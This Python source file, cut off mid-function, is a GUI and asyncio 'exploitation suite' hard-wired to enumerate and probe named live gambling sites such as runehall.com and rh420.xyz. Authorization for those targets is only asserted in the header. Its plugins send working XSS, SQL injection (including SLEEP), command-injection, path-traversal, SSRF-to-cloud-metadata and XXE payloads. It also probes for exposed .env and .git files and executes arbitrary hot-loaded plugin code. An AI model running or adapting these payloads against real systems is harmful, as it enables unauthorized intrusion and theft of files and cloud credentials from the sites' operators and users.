#!/usr/bin/env python3
"""
redops_aio_full.py — Turnkey All-in-One Tkinter GUI & AsyncIO Deep Enumeration,
Origin/VHost Correlation, Cloudflare Edge Posture, SPA/Laravel Session Bootstrap,
Circuit-Breaker Failover, Hot-Reload, Chaos Console, Plugin Hub & Verified Exploitation Suite.

Zero external dependencies. Zero stubs. Zero placeholders.
Authorized Scope: runehall.com, rh420.xyz, api.runehall.kodakgp.com, lootwave.com & owned staging targets.
"""

from __future__ import annotations

import abc
import argparse
import asyncio
import base64
import dataclasses
import datetime
import hashlib
import importlib.util
import inspect
import ipaddress
import json
import math
import os
import queue
import re
import socket
import ssl
import statistics
import struct
import sys
import threading
import time
import tkinter as tk
from tkinter import filedialog, messagebox, scrolledtext, ttk
import urllib.parse
import urllib.request
from pathlib import Path
from typing import Any, Callable, Dict, List, Optional, Sequence, Set, Tuple


# ============================================================================
# Constants & Scoped Perspectives
# ============================================================================

CLOUDFLARE_IPV4_CIDRS = tuple(
    ipaddress.ip_network(cidr)
    for cidr in (
        "173.245.48.0/20", "103.21.244.0/22", "103.22.200.0/22", "103.31.4.0/22",
        "141.101.64.0/18", "108.162.192.0/18", "190.93.240.0/20", "188.114.96.0/20",
        "197.234.240.0/22", "198.41.128.0/17", "162.158.0.0/15", "104.16.0.0/13",
        "104.24.0.0/14", "172.64.0.0/13", "131.0.72.0/22",
    )
)

DEFAULT_SCOPED_DOMAINS = (
    "runehall.com",
    "rh420.xyz",
    "lootwave.com",
    "runehall.kodakgp.com",
)

DEFAULT_SUBDOMAINS = (
    "420", "69", "www", "api", "app", "admin", "portal", "auth", "sso", "login",
    "account", "staging", "stage", "dev", "test", "qa", "beta", "sandbox",
    "internal", "ws", "wss", "socket", "sockets", "stream", "cdn", "assets",
    "static", "media", "img", "files", "dl", "download", "docs", "status",
    "health", "metrics", "monitor", "grafana", "prometheus", "kibana", "logs",
    "mail", "smtp", "imap", "pop", "mx", "ns1", "ns2", "vpn", "gw", "gateway",
    "proxy", "edge", "origin", "db", "sql", "redis", "cache", "queue", "worker",
    "jobs", "cron", "hook", "hooks", "webhook", "webhooks", "payments", "pay",
    "billing", "shop", "store", "wallet", "vault", "vaults", "ops", "blog",
    "crash", "jbl", "mcp-node", "p2", "runehall", "sunrise", "thor", "v2",
)

SCOPED_SEED_ENDPOINTS: Tuple[Tuple[str, str], ...] = (
    ("GET", "https://420.rh420.xyz/"),
    ("GET", "https://420.rh420.xyz:6005/"),
    ("GET", "https://420.runehall.com/"),
    ("GET", "https://69.rh420.xyz/"),
    ("GET", "https://69.runehall.com/"),
    ("GET", "https://api.rh420.xyz/"),
    ("GET", "https://api.rh420.xyz/api/boosts"),
    ("GET", "https://api.rh420.xyz/api/casino/american-roulette"),
    ("GET", "https://api.rh420.xyz/api/casino/baccarat"),
    ("GET", "https://api.rh420.xyz/api/casino/blackjack"),
    ("GET", "https://api.rh420.xyz/api/casino/chests"),
    ("GET", "https://api.rh420.xyz/api/casino/crash/history"),
    ("GET", "https://api.rh420.xyz/api/casino/lucky-wheel"),
    ("GET", "https://api.rh420.xyz/api/casino/slots"),
    ("GET", "https://api.rh420.xyz/api/fairness/seed"),
    ("GET", "https://api.rh420.xyz/api/site"),
    ("GET", "https://api.rh420.xyz/api/site-status"),
    ("GET", "https://api.rh420.xyz/api/vip/ranks"),
    ("GET", "https://api.runehall.com/"),
    ("GET", "https://runehall.com/"),
    ("GET", "https://runehall.com/robots.txt"),
    ("GET", "https://runehall.com/sitemap.xml"),
    ("GET", "https://api.runehall.kodakgp.com/"),
    ("OPTIONS", "https://api.runehall.kodakgp.com/"),
    ("GET", "https://blog.runehall.com/"),
    ("GET", "https://cdn.rh420.xyz/"),
    ("GET", "https://cdn.runehall.com/"),
    ("GET", "https://crash.runehall.com/"),
    ("GET", "https://jbl.runehall.com/"),
    ("GET", "https://mcp-node.runehall.com/"),
    ("GET", "https://p2.rh420.xyz/"),
    ("GET", "https://p2.runehall.com/"),
    ("GET", "https://rh420.xyz/"),
    ("GET", "https://rh420.xyz/robots.txt"),
    ("GET", "https://rh420.xyz/sitemap.xml"),
    ("GET", "https://runehall.kodakgp.com/"),
    ("GET", "https://runehall.kodakgp.com/api/kodakgp/health"),
    ("GET", "https://runehall.runehall.com/"),
    ("GET", "https://sockets.runehall.com/"),
    ("GET", "https://staging.runehall.com/"),
    ("GET", "https://sunrise.runehall.com/"),
    ("GET", "https://thor.rh420.xyz/"),
    ("GET", "https://v2.rh420.xyz/"),
    ("GET", "https://ws.rh420.xyz/"),
    ("GET", "https://wss.runehall.com/"),
    ("GET", "https://www.rh420.xyz/"),
    ("GET", "https://www.runehall.com/"),
    ("GET", "https://www.v2.rh420.xyz/"),
)

ENUM_PATHS = (
    "/.git/HEAD", "/.env", "/.well-known/security.txt", "/robots.txt",
    "/sitemap.xml", "/health", "/healthz", "/ready", "/status", "/metrics",
    "/debug", "/debug/vars", "/debug/pprof/", "/swagger.json", "/openapi.json",
    "/api/openapi.json", "/graphql", "/server-status", "/favicon.ico",
    "/api/site", "/api/site-status", "/api/fairness/seed", "/api/vip/ranks",
    "/api/kodakgp/health",
)

COMMON_PARAMS = (
    "id", "q", "search", "query", "name", "user", "username", "item", "cat",
    "page", "file", "path", "lang", "url", "next", "return", "redirect",
    "callback", "message", "input", "value", "sort", "order", "filter",
    "email", "token", "user_id", "uid", "post", "slug",
)

SQLI_ERROR_SIGS = (
    "you have an error in your sql syntax",
    "unclosed quotation mark after the character string",
    "pg_query()",
    "syntax error at or near",
    "sqlite3.operationalerror",
    "ora-01756: quoted string not properly terminated",
    "ora-00933: sql command not properly ended",
    "mysql_fetch_array()",
    "mysql_fetch_assoc()",
    "mysql_num_rows()",
    "supplied argument is not a valid mysql",
    "sqlstate[",
    "microsoft ole db provider for sql server",
    "odbc sql server driver",
    "invalid query",
)

DEFAULT_BROWSER_UA = (
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
)

PLUGIN_DIRS = (
    Path("plugins"),
    Path.home() / ".redops" / "plugins",
)

PLUGIN_STATE_FILE = Path.home() / ".redops" / "plugins.json"


# ============================================================================
# Dataclasses
# ============================================================================

@dataclasses.dataclass
class EndpointNode:
    url: str
    priority: int
    tier: str
    source: str


@dataclasses.dataclass
class Finding:
    severity: str
    module: str
    target: str
    title: str
    evidence: str
    remediation: str
    elapsed_ms: float


# ============================================================================
# Session & Perspective Header Builder
# ============================================================================

def build_app_headers(cfg: Dict[str, Any], default_origin: str = "https://rh420.xyz") -> Dict[str, str]:
    """
    Constructs the exact header profile expected by the SPA / Laravel-Echo stack:
      Accept: application/json
      Authorization: Bearer <token>
      Content-Type: application/json (when body sent)
      X-XSRF-TOKEN: <token>
      X-Requested-With: XMLHttpRequest
      X-Socket-Id: <socket id>
      Origin / Referer / Browser User-Agent
    """
    origin = str(cfg.get("origin") or default_origin).rstrip("/")
    referer = str(cfg.get("referer") or f"{origin}/")
    ua = str(cfg.get("user_agent") or DEFAULT_BROWSER_UA)
    hdrs: Dict[str, str] = {
        "Accept": "application/json, text/plain, */*",
        "X-Requested-With": "XMLHttpRequest",
        "Origin": origin,
        "Referer": referer,
        "User-Agent": ua,
    }
    bearer = str(cfg.get("bearer_token") or "").strip()
    if bearer:
        hdrs["Authorization"] = bearer if bearer.lower().startswith("bearer ") else f"Bearer {bearer}"
    xsrf = str(cfg.get("xsrf_token") or "").strip()
    if xsrf:
        hdrs["X-XSRF-TOKEN"] = xsrf
    socket_id = str(cfg.get("socket_id") or "").strip()
    if socket_id:
        hdrs["X-Socket-Id"] = socket_id
    cookie = str(cfg.get("cookie") or "").strip()
    if cookie:
        hdrs["Cookie"] = cookie
    return hdrs


def extract_xsrf_and_cookies(set_cookie_headers: Sequence[str]) -> Tuple[str, str]:
    """Parses Set-Cookie headers to extract cookie pairs and URL-decoded XSRF-TOKEN."""
    pairs: List[str] = []
    xsrf_val = ""
    for raw in set_cookie_headers:
        first = raw.split(";", 1)[0].strip()
        if "=" not in first:
            continue
        k, v = first.split("=", 1)
        pairs.append(f"{k}={v}")
        if k == "XSRF-TOKEN":
            xsrf_val = urllib.parse.unquote(v)
    return "; ".join(pairs), xsrf_val


# ============================================================================
# Plugin Hub — base types, context, registry
# ============================================================================

@dataclasses.dataclass
class PluginContext:
    target_url: str
    host: str
    port: int
    use_tls: bool
    host_hdr: str
    base: str
    timeout: float
    stall_sec: float
    plugin_name: str
    findings: List[Finding]
    on_finding: Optional[Callable[[Finding], None]]
    cfg: Dict[str, Any]
    session_headers: Dict[str, str] = dataclasses.field(default_factory=dict)

    async def req(
        self,
        method: str,
        path_qs: str,
        *,
        extra_headers: Optional[Dict[str, str]] = None,
        body: Optional[bytes] = None,
        timeout: Optional[float] = None,
        max_body: int = 131072,
    ) -> Tuple[Optional[int], Dict[str, List[str]], bytes, float, Optional[str]]:
        merged: Dict[str, str] = dict(self.session_headers)
        if extra_headers:
            merged.update(extra_headers)
        return await async_raw_http(
            self.host, self.port, self.use_tls, self.host, self.host_hdr,
            method, path_qs, extra_headers=merged, body=body,
            timeout=(timeout if timeout is not None else self.timeout),
            max_body=max_body,
        )

    def emit(
        self,
        severity: str,
        target: str,
        title: str,
        evidence: str = "",
        remediation: str = "",
        elapsed_ms: float = 0.0,
    ) -> None:
        emit_finding(
            self.findings, self.on_finding,
            severity, self.plugin_name, target, title, evidence, remediation, elapsed_ms,
        )


class ExploitPlugin(abc.ABC):
    """Base for every plugin. Subclasses must set `name` and implement `run`."""

    name: str = ""
    description: str = ""
    category: str = "exploit"
    default_enabled: bool = True
    author: str = "builtin"

    @abc.abstractmethod
    async def run(self, ctx: PluginContext) -> None: ...


class PluginRegistry:
    """Discovers, registers and executes ExploitPlugin subclasses."""

    def __init__(self) -> None:
        self.plugins: Dict[str, ExploitPlugin] = {}
        self.sources: Dict[str, str] = {}
        self.errors: List[str] = []

    def register(self, plugin: ExploitPlugin, source: str = "builtin") -> None:
        if not plugin.name:
            self.errors.append(f"plugin {type(plugin).__name__} has empty name; skipped")
            return
        self.plugins[plugin.name] = plugin
        self.sources[plugin.name] = source

    def discover(self, dirs: Sequence[Path]) -> int:
        loaded = 0
        for d in dirs:
            if not d.exists():
                continue
            for pyfile in sorted(d.glob("*.py")):
                if pyfile.name.startswith("_"):
                    continue
                loaded += self._load_file(pyfile)
        return loaded

    def _load_file(self, pyfile: Path) -> int:
        try:
            mod_name = f"redops_plugin_{pyfile.stem}"
            spec = importlib.util.spec_from_file_location(mod_name, pyfile)
            if spec is None or spec.loader is None:
                self.errors.append(f"{pyfile}: cannot build import spec")
                return 0
            mod = importlib.util.module_from_spec(spec)
            spec.loader.exec_module(mod)
        except Exception as exc:
            self.errors.append(f"{pyfile}: {type(exc).__name__}: {exc}")
            return 0
        loaded = 0
        for _, cls in inspect.getmembers(mod, inspect.isclass):
            if issubclass(cls, ExploitPlugin) and cls is not ExploitPlugin and cls.name:
                try:
                    inst = cls()
                    self.register(inst, source=str(pyfile))
                    loaded += 1
                except Exception as exc:
                    self.errors.append(f"{pyfile}::{cls.__name__}: {exc}")
        return loaded

    def load_from_code(self, code: str, filename: str) -> int:
        """Hot-load a plugin from source text. Returns count of registered plugins."""
        for d in PLUGIN_DIRS:
            if d.exists():
                target_dir = d
                break
        else:
            target_dir = PLUGIN_DIRS[0]
            target_dir.mkdir(parents=True, exist_ok=True)
        target = target_dir / filename
        target.write_text(code, encoding="utf-8")
        return self._load_file(target)

    def enabled_list(self, enabled: Optional[Set[str]]) -> List[ExploitPlugin]:
        if not enabled:
            return [p for p in self.plugins.values() if p.default_enabled]
        return [p for n, p in self.plugins.items() if n in enabled]

    def all_names(self) -> List[str]:
        return sorted(self.plugins.keys())


PLUGIN_REGISTRY = PluginRegistry()


# ============================================================================
# Built-in Perspective, Recon & Exploitation Plugins
# ============================================================================

class CfEdgePosturePlugin(ExploitPlugin):
    name = "cf_edge_posture"
    description = "Audits Cloudflare Managed Challenge gating (Cf-Mitigated), HSTS, CSP, and COOP/COEP posture"
    category = "posture"

    async def run(self, ctx: PluginContext) -> None:
        probe = ctx.cfg.get("probe_path", "/") or "/"
        st, h, b, ms, err = await ctx.req("GET", probe, max_body=8192)
        if st is None:
            ctx.emit("INFO", ctx.base + probe, f"Target unreachable ({err})", "", "", ms)
            return

        cf_mitigated = (h.get("cf-mitigated") or [""])[0]
        server = (h.get("server") or [""])[0]
        hsts = (h.get("strict-transport-security") or [""])[0]
        csp = (h.get("content-security-policy") or [""])[0]
        xcto = (h.get("x-content-type-options") or [""])[0]
        xfo = (h.get("x-frame-options") or [""])[0]
        xxss = (h.get("x-xss-protection") or [""])[0]

        if st == 403 and "challenge" in cf_mitigated.lower():
            ctx.emit(
                "INFO", ctx.base + probe,
                "Cloudflare Managed Challenge active (Cf-Mitigated: challenge)",
                f"HTTP=403 server={server} bytes={len(b)} csp={csp[:96]}",
                "If API/bot consumers require access, scope WAF Managed Challenge rules away from API paths or use mTLS/token rules.",
                ms,
            )
            return

        gaps: List[str] = []
        if ctx.use_tls and not hsts:
            gaps.append("missing Strict-Transport-Security")
        if not xcto:
            gaps.append("missing X-Content-Type-Options")
        if not xfo and "frame-ancestors" not in csp.lower():
            gaps.append("missing X-Frame-Options/CSP frame-ancestors")
        if xxss and "1" in xxss:
            gaps.append("legacy X-XSS-Protection header present without CSP")

        if gaps:
            ctx.emit(
                "LOW", ctx.base + probe,
                f"Edge/app security header asymmetry: {', '.join(gaps)}",
                f"HTTP={st} server={server or 'n/a'} hsts={hsts or 'absent'}",
                "Standardize Strict-Transport-Security (max-age=31536000; includeSubDomains) and CSP across all rh420/runehall/kodakgp hosts.",
                ms,
            )
        else:
            ctx.emit(
                "PASS", ctx.base + probe,
                "Edge security headers hardened (HSTS + nosniff + framing controls)",
                f"HTTP={st} hsts={hsts}", "", ms,
            )


class SessionBootstrapPlugin(ExploitPlugin):
    name = "session_bootstrap"
    description = "Validates XSRF-TOKEN + rh_session cookie issuance and SPA/Laravel JSON handshake"
    category = "posture"

    async def run(self, ctx: PluginContext) -> None:
        st, h, b, ms, err = await ctx.req("GET", "/", max_body=8192)
        if st is None:
            ctx.emit("INFO", ctx.base + "/", f"Bootstrap GET / failed ({err})", "", "", ms)
            return
        cookies = h.get("set-cookie", [])
        if not cookies:
            ctx.emit("INFO", ctx.base + "/", f"No session/XSRF cookies issued on GET / (HTTP {st})", "", "", ms)
            return

        cookie_hdr, xsrf_tok = extract_xsrf_and_cookies(cookies)
        if cookie_hdr and not ctx.session_headers.get("Cookie"):
            ctx.session_headers["Cookie"] = cookie_hdr
        if xsrf_tok and not ctx.session_headers.get("X-XSRF-TOKEN"):
            ctx.session_headers["X-XSRF-TOKEN"] = xsrf_tok

        has_xsrf = any(c.startswith("XSRF-TOKEN=") for c in cookies)
        has_sess = any(c.startswith("rh_session=") for c in cookies)
        ct = (h.get("content-type") or [""])[0]
        ctx.emit(
            "PASS", ctx.base + "/",
            f"Session bootstrap active (XSRF-TOKEN={has_xsrf}, rh_session={has_sess})",
            f"HTTP={st} content-type={ct} xsrf_len={len(xsrf_tok)}",
            "", ms,
        )


class EndpointInventoryPlugin(ExploitPlugin):
    name = "endpoint_inventory"
    description = "Checks HTTP/HTTPS reachability, OPTIONS preflight, and response headers for scoped seed endpoints"
    category = "recon"

    async def run(self, ctx: PluginContext) -> None:
        matched: List[Tuple[str, str]] = []
        for method, raw_url in SCOPED_SEED_ENDPOINTS:
            u = urllib.parse.urlparse(raw_url)
            if u.hostname and (u.hostname == ctx.host or u.hostname.endswith("." + ctx.host)):
                u_port = u.port or (443 if u.scheme == "https" else 80)
                if u_port == ctx.port:
                    p_qs = (u.path or "/") + (f"?{u.query}" if u.query else "")
                    matched.append((method, p_qs))
        if not matched:
            matched = [("GET", ctx.cfg.get("probe_path", "/") or "/")]

        for method, p_qs in matched[:16]:
            st, h, b, ms, err = await ctx.req(method, p_qs, max_body=4096)
            if st is None:
                ctx.emit("INFO", f"{ctx.base}{p_qs}", f"{method} unreachable ({err})", "", "", ms)
            elif st == 403 and "challenge" in (h.get("cf-mitigated") or [""])[0].lower():
                ctx.emit("INFO", f"{ctx.base}{p_qs}", f"{method} gated by Cloudflare challenge (HTTP 403)",
                         f"cf-mitigated=challenge bytes={len(b)}", "", ms)
            elif st in (200, 204, 301, 302, 401, 403, 405):
                allow = ", ".join(h.get("allow", []))
                acao = ", ".join(h.get("access-control-allow-origin", []))
                ctx.emit("PASS", f"{ctx.base}{p_qs}", f"{method} responded HTTP {st}",
                         f"bytes={len(b)} allow={allow or 'n/a'} acao={acao or 'n/a'}", "", ms)


class XssReflectionPlugin(ExploitPlugin):
    name = "xss_reflection"
    description = "Detects unescaped reflection of injection payloads in HTML/attribute context"
    category = "exploit"

    async def run(self, ctx: PluginContext) -> None:
        canary = "AIO_XSS_" + os.urandom(4).hex()
        payload = f"{canary}'\"<svg onload=alert(1)>"
        probe = ctx.cfg.get("probe_path", "/") or "/"
        found = False
        for param in COMMON_PARAMS:
            qs = f"{probe}?{param}={urllib.parse.quote(payload, safe='')}"
            st, _h, b, ms, _err = await ctx.req("GET", qs)
            if st is None:
                continue
            text = b.decode("utf-8", errors="replace")
            if payload in text:
                ctx.emit("CRITICAL", ctx.base + qs,
                         f"Unescaped reflection on '{param}' (verified XSS)",
                         f"payload reflected verbatim HTTP={st}",
                         "Context-encode output (HTML/attr/JS) and deploy strict CSP.", ms)
                found = True
                return
            if canary in text:
                if f'"{canary}' in text or f"'{canary}" in text:
                    ctx.emit("HIGH", ctx.base + qs,
                             f"Attribute-context reflection on '{param}'",
                             f"canary in quoted attribute HTTP={st}",
                             "Escape attribute values and reject raw quotes.", ms)
                    found = True
                    return
                ctx.emit("MEDIUM", ctx.base + qs,
                         f"Partial reflection (encoded) on '{param}'",
                         f"canary present, payload stripped HTTP={st}",
                         "Confirm output encoding is complete at all sinks.", ms)
                found = True
                return
        if not found:
            ctx.emit("PASS", ctx.target_url, "No XSS reflection detected",
                     f"tested {len(COMMON_PARAMS)} params on {probe}", "", 0.0)


class OpenRedirectPlugin(ExploitPlugin):
    name = "open_redirect"
    description = "Verifies open redirect via common redirect parameters"
    category = "exploit"

    PARAMS = ("next", "redirect", "returnTo", "return", "url", "dest", "continue", "target", "r", "callback")

    async def run(self, ctx: PluginContext) -> None:
        probe = ctx.cfg.get("probe_path", "/") or "/"
        evil = "https://aio-openredirect.invalid/probe"
        sep = "&" if "?" in probe else "?"
        for param in self.PARAMS:
            qs = f"{probe}{sep}{param}={urllib.parse.quote(evil, safe='')}"
            st, h, _b, ms, _err = await ctx.req("GET", qs, max_body=4096)
            if st in (301, 302, 303, 307, 308):
                locs = h.get("location", [])
                if any("aio-openredirect.invalid" in lv.lower() for lv in locs):
                    ctx.emit("HIGH", ctx.base + qs,
                             f"Open redirect via '{param}'",
                             f"HTTP {st} Location={locs[0]}",
                             "Allowlist relative paths or exact trusted origins.", ms)
                    return
        ctx.emit("PASS", ctx.target_url, "No open redirect detected", f"tested {len(self.PARAMS)} params", "", 0.0)


class PathTraversalPlugin(ExploitPlugin):
    name = "path_traversal"
    description = "Verifies file-read path traversal against common POSIX targets"
    category = "exploit"

    PAYLOADS = ("..%2f..%2f..%2fetc%2fpasswd", "..%2f..%2f..%2fetc%2fhostname", "%2e%2e%2f%2e%2e%2fetc%2fpasswd")

    async def run(self, ctx: PluginContext) -> None:
        probe = (ctx.cfg.get("probe_path", "/") or "/").rstrip("/")
        for param in ("file", "path", "page", "include", "doc", "template", "view"):
            for payload in self.PAYLOADS:
                qs = f"{probe}?{param}={payload}"
                st, _h, b, ms, _err = await ctx.req("GET", qs)
                if st != 200:
                    continue
                text = b.decode("utf-8", errors="replace")
                if "root:x:0:0:" in text or "root:*:0:0:" in text:
                    ctx.emit("CRITICAL", ctx.base + qs,
                             f"Path traversal — /etc/passwd disclosed via '{param}'",
                             f"HTTP={st} bytes={len(b)}",
                             "Canonicalize path under a strict root and reject traversal segments.", ms)
                    return
                lines = [ln for ln in text.splitlines() if ln and len(ln) <= 64 and " " not in ln]
                if param and lines and re.match(r"^[a-zA-Z0-9][a-zA-Z0-9._-]{0,62}$", lines[0]) and "hostname" in payload:
                    ctx.emit("HIGH", ctx.base + qs,
                             f"Path traversal — /etc/hostname disclosed via '{param}'",
                             f"HTTP={st} leaked_line={lines[0][:64]}",
                             "Canonicalize path under a strict root and reject traversal segments.", ms)
                    return
        ctx.emit("PASS", ctx.target_url, "No path traversal detected", f"tested {len(self.PAYLOADS)} payloads", "", 0.0)


class SqliPlugin(ExploitPlugin):
    name = "sqli"
    description = "SQL injection verification (error-based, boolean differential, time-based)"
    category = "exploit"

    async def run(self, ctx: PluginContext) -> None:
        probe = ctx.cfg.get("probe_path", "/") or "/"
        baseline_st, _h, baseline_b, baseline_ms, _err = await ctx.req("GET", probe)
        baseline_len = len(baseline_b)

        for param in COMMON_PARAMS:
            payload = urllib.parse.quote("'\"" + "9z9q9z")
            qs = f"{probe}?{param}={payload}"
            st, _h, b, ms, _err = await ctx.req("GET", qs)
            if st is None:
                continue
            low = b.decode("utf-8", errors="replace").lower()
            for sig in SQLI_ERROR_SIGS:
                if sig in low:
                    ctx.emit("HIGH", ctx.base + qs,
                             f"SQL error signature on '{param}' (error-based SQLi)",
                             f"signature='{sig}' HTTP={st}",
                             "Use parameterized queries and suppress raw DB errors.", ms)
                    return

        for param in COMMON_PARAMS[:12]:
            t_val = urllib.parse.quote("1' AND '1'='1")
            f_val = urllib.parse.quote("1' AND '1'='2")
            t_st, _th, t_b, _tm, _te = await ctx.req("GET", f"{probe}?{param}={t_val}")
            f_st, _fh, f_b, _fm, _fe = await ctx.req("GET", f"{probe}?{param}={f_val}")
            if t_st is None or f_st is None or t_st != f_st:
                continue
            t_len, f_len = len(t_b), len(f_b)
            if t_len != f_len and abs(t_len - f_len) > max(64, baseline_len // 10):
                t2_st, _t2h, t2_b, _t2m, _t2e = await ctx.req("GET", f"{probe}?{param}={t_val}")
                if t2_st == t_st and len(t2_b) == t_len:
                    ctx.emit("HIGH", ctx.base + probe,
                             f"Boolean-based SQLi on '{param}'",
                             f"true_len={t_len} false_len={f_len} delta={abs(t_len - f_len)}",
                             "Use parameterized queries.", 0.0)
                    return

        for param in ("id", "user", "username", "search", "q"):
            t_payload = urllib.parse.quote("1' AND SLEEP(2)-- -")
            t0 = time.perf_counter()
            await ctx.req("GET", f"{probe}?{param}={t_payload}", timeout=max(ctx.timeout, 6.0))
            elapsed = (time.perf_counter() - t0) * 1000.0
            if elapsed - baseline_ms > 1500 and elapsed > 1800:
                b_st, _bh, _bb, b_ms, _be = await ctx.req("GET", f"{probe}?{param}=1", timeout=max(ctx.timeout, 3.0))
                if b_st is not None and elapsed - b_ms > 1400:
                    ctx.emit("HIGH", ctx.base + probe,
                             f"Time-based SQLi on '{param}' (SLEEP(2) induced delay)",
                             f"delta_ms={elapsed - b_ms:.0f}", "Use parameterized queries.", elapsed)
                    return
        ctx.emit("PASS", ctx.target_url, "No SQL injection detected",
                 f"tested error/boolean/time across {len(COMMON_PARAMS)} params", "", 0.0)


class CmdiPlugin(ExploitPlugin):
    name = "cmdi"
    description = "Command injection verification via time-based sleep probe"
    category = "exploit"

    async def run(self, ctx: PluginContext) -> None:
        probe = ctx.cfg.get("probe_path", "/") or "/"
        st_b, _hb, _bb, base_ms, _eb = await ctx.req("GET", probe)
        for param in ("cmd", "exec", "command", "shell", "ping", "host", "ip", "addr", "domain", "target"):
            for sep in (";", "|", "&&", "`", "$("):
                payload = urllib.parse.quote(f"127.0.0.1{sep} sleep 2")
                qs = f"{probe}?{param}={payload}"
                t0 = time.perf_counter()
                st, _h, _b, _ms, _err = await ctx.req("GET", qs, timeout=max(ctx.timeout, 6.0))
                elapsed = (time.perf_counter() - t0) * 1000.0
                if elapsed - base_ms > 1500 and elapsed > 1800 and st is not None:
                    ctx.emit("CRITICAL", ctx.base + qs,
                             f"Command injection via '{param}' (separator '{sep}')",
                             f"sleep(2) delta={elapsed - base_ms:.0f}ms HTTP={st}",
                             "Never pass untrusted input to a shell; use arg arrays.", elapsed)
                    return
        ctx.emit("PASS", ctx.target_url, "No command injection detected",
                 "tested time-based sleep probes", "", 0.0)


class SstiPlugin(ExploitPlugin):
    name = "ssti"
    description = "Server-side template injection verification (math probes)"
    category = "exploit"

    async def run(self, ctx: PluginContext) -> None:
        probe = ctx.cfg.get("probe_path", "/") or "/"
        payloads = (
            ("{{7*7}}", "49"), ("${7*7}}", "49"), ("<%= 7*7 %>", "49"),
            ("{{7*'7'}}", "7777777"), ("#{7*7}", "49"),
        )
        for param in ("name", "q", "template", "message", "content", "title", "preview"):
            for pay, expected in payloads:
                qs = f"{probe}?{param}={urllib.parse.quote(pay, safe='')}"
                st, _h, b, ms, _err = await ctx.req("GET", qs)
                if st is None:
                    continue
                text = b.decode("utf-8", errors="replace")
                if expected in text and pay not in text:
                    ctx.emit("CRITICAL", ctx.base + qs,
                             f"SSTI on '{param}' — {pay} evaluated to {expected}",
                             f"HTTP={st} confirmed_evaluation",
                             "Do not pass user input through a template engine; use static templates.", ms)
                    return
        ctx.emit("PASS", ctx.target_url, "No SSTI detected", "tested 5 template dialects", "", 0.0)


class SsrfPlugin(ExploitPlugin):
    name = "ssrf"
    description = "SSRF verification via internal/localhost/metadata target probes"
    category = "exploit"

    INTERNAL_TARGETS = (
        "http://127.0.0.1/",
        "http://127.0.0.1:22/",
        "http://169.254.169.254/latest/meta-data/",
        "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    )

    async def run(self, ctx: PluginContext) -> None:
        probe = ctx.cfg.get("probe_path", "/") or "/"
        base_st, _bh, base_b, base_ms, _be = await ctx.req(
            "GET", f"{probe}?url={urllib.parse.quote('http://aio-nonexistent-xyz.invalid/')}", max_body=8192
        )
        base_len = len(base_b)
        for param in ("url", "uri", "target", "dest", "destination", "redirect", "image", "fetch", "src", "file", "link"):
            for internal in self.INTERNAL_TARGETS:
                qs = f"{probe}?{param}={urllib.parse.quote(internal, safe='')}"
                st, _h, b, ms, err = await ctx.req("GET", qs, max_body=16384)
                if st is None:
                    continue
                text = b.decode("utf-8", errors="replace")
                if "169.254.169.254" in internal and ("AccessKeyId" in text or "SecretAccessKey" in text or "security-credentials" in text):
                    ctx.emit("CRITICAL", ctx.base + qs,
                             f"SSRF to cloud metadata on '{param}'",
                             f"metadata fields leaked HTTP={st}",
                             "Block outbound requests to metadata endpoints; use IMDSv2.", ms)
                    return
                if "127.0.0.1:22" in internal and ("SSH-" in text and ("OpenSSH" in text or "Dropbear" in text)):
                    ctx.emit("CRITICAL", ctx.base + qs,
                             f"SSRF to internal SSH service on '{param}'",
                             f"SSH banner leaked HTTP={st}",
                             "Block outbound to internal/loopback addresses at the app layer.", ms)
                    return
                if st == 200 and len(b) > max(32, base_len + 32) and base_st != 200:
                    ctx.emit("HIGH", ctx.base + qs,
                             f"SSRF candidate on '{param}' (internal target returned {len(b)} bytes)",
                             f"internal={internal} HTTP={st} bytes={len(b)} baseline_bytes={base_len}",
                             "Allowlist outbound destinations or block internal/loopback ranges.", ms)
                    return
        ctx.emit("PASS", ctx.target_url, "No SSRF detected", "tested loopback and metadata endpoints", "", 0.0)


class XxePlugin(ExploitPlugin):
    name = "xxe"
    description = "XML external entity verification via file disclosure"
    category = "exploit"

    async def run(self, ctx: PluginContext) -> None:
        probe = ctx.cfg.get("probe_path", "/") or "/"
        payload = (
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/hostname">]>'
            '<foo>&xxe;</foo>'
        ).encode("ascii")
        for param in ("xml", "data", "payload", "input", "body"):
            qs = f"{probe}?{param}={urllib.parse.quote(payload.decode('ascii'), safe='')}"
            st, _h, b, ms, _err = await ctx.req("GET", qs, max_body=16384)
            if st is not None:
                text = b.decode("utf-8", errors="replace")
                lines = [ln for ln in text.splitlines() if ln and len(ln) <= 64 and " " not in ln]
                if lines and re.match(r"^[a-zA-Z0-9][a-zA-Z0-9._-]{0,62}$", lines[0]):
                    ctx.emit("CRITICAL", ctx.base + qs,
                             f"XXE file disclosure via GET '{param}'",
                             f"/etc/hostname leaked: {lines[0][:64]}",
                             "Disable DTD processing in XML parsers (defusedxml etc.).", ms)
                    return
        for ct in ("application/xml", "text/xml"):
            st, _h, b, ms, _err = await ctx.req(
                "POST", probe, body=payload,
                extra_headers={"Content-Type": ct, "Content-Length": str(len(payload))},
                max_body=16384,
            )
            if st is None:
                continue
            text = b.decode("utf-8", errors="replace")
            lines = [ln for ln in text.splitlines() if ln and len(ln) <= 64 and " " not in ln]
            if lines and re.match(r"^[a-zA-Z0-9][a-zA-Z0-9._-]{0,62}$", lines[0]):
                ctx.emit("CRITICAL", ctx.base + probe,
                         f"XXE file disclosure via POST ({ct})",
                         f"/etc/hostname leaked: {lines[0][:64]}",
                         "Disable DTD processing in XML parsers.", ms)
                return
        ctx.emit("PASS", ctx.target_url, "No XXE detected", "GET + POST variants tested", "", 0.0)


class CrlfInjectionPlugin(ExploitPlugin):
    name = "crlf"
    description = "CRLF injection verification in redirect/return parameters"
    category = "exploit"

    async def run(self, ctx: PluginContext) -> None:
        probe = ctx.cfg.get("probe_path", "/") or "/"
        marker = "AIO-CRLF-" + os.urandom(3).hex()
        for param in ("next", "redirect", "url", "return", "returnTo", "continue"):
            pay = f"https://example.com/%0d%0aX-{marker}: injected"
            qs = f"{probe}?{param}={urllib.parse.quote(pay, safe='')}"
            st, h, _b, ms, _err = await ctx.req("GET", qs, max_body=4096)
            if st is None:
                continue
            for k, vals in h.items():
